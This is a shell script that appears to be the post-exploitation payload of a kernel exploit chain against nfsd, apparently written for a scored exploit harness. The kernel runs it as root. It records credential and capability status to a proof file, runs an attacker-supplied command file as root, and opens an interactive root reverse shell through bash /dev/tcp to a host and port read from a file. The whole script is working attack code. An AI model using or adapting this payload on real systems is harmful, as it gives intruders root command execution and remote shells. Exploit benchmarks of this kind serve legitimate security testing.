#!/bin/sh
# tf2_payload.sh -- installed as /srv/nfs/shared/x and run by the kernel
# usermodehelper spawned from the nfsd OOB chain (CVE-2026-99362).
#
# Three independent jobs, all optional except the first:
#   1. proof   : /srv/nfs/shared/p (id mode; the harness scores this file)
#   2. one-shot: /tmp/tf_cmd (attacker-written, world-readable) is run as root
#                and its output lands in /srv/nfs/shared/out -- useful because
#                the chain's post-trigger oops only leaves ~100 ms of life.
#   3. shell   : /tmp/tf_shell ("<host> <port>") gets an interactive root
#                shell.  The shell replaces this process, so the nfsd worker
#                waiting in call_usermodehelper_exec_work(UMH_WAIT_PROC) stays
#                blocked (the callback never returns -> no re-entry storm)
#                while the shell runs in its own kernel_thread context.
set +e

{
    id
    grep -E '^(Name|PPid|Uid|Gid|CapEff|NoNewPrivs|Seccomp):' /proc/self/status
    cat /proc/sys/kernel/random/uuid
} > /srv/nfs/shared/p 2>/dev/null
cp /srv/nfs/shared/p /tmp/p 2>/dev/null

if [ -r /tmp/tf_cmd ]; then
    /bin/sh /tmp/tf_cmd > /srv/nfs/shared/out 2>&1
    chmod 644 /srv/nfs/shared/out 2>/dev/null
fi

if [ -r /tmp/tf_shell ]; then
    set -- $(cat /tmp/tf_shell 2>/dev/null)
    if [ -n "$1" ] && [ -n "$2" ] && [ -x /bin/bash ]; then
        exec /bin/bash -c "exec /bin/bash -i >& /dev/tcp/$1/$2 0>&1"
    fi
fi
exit 0
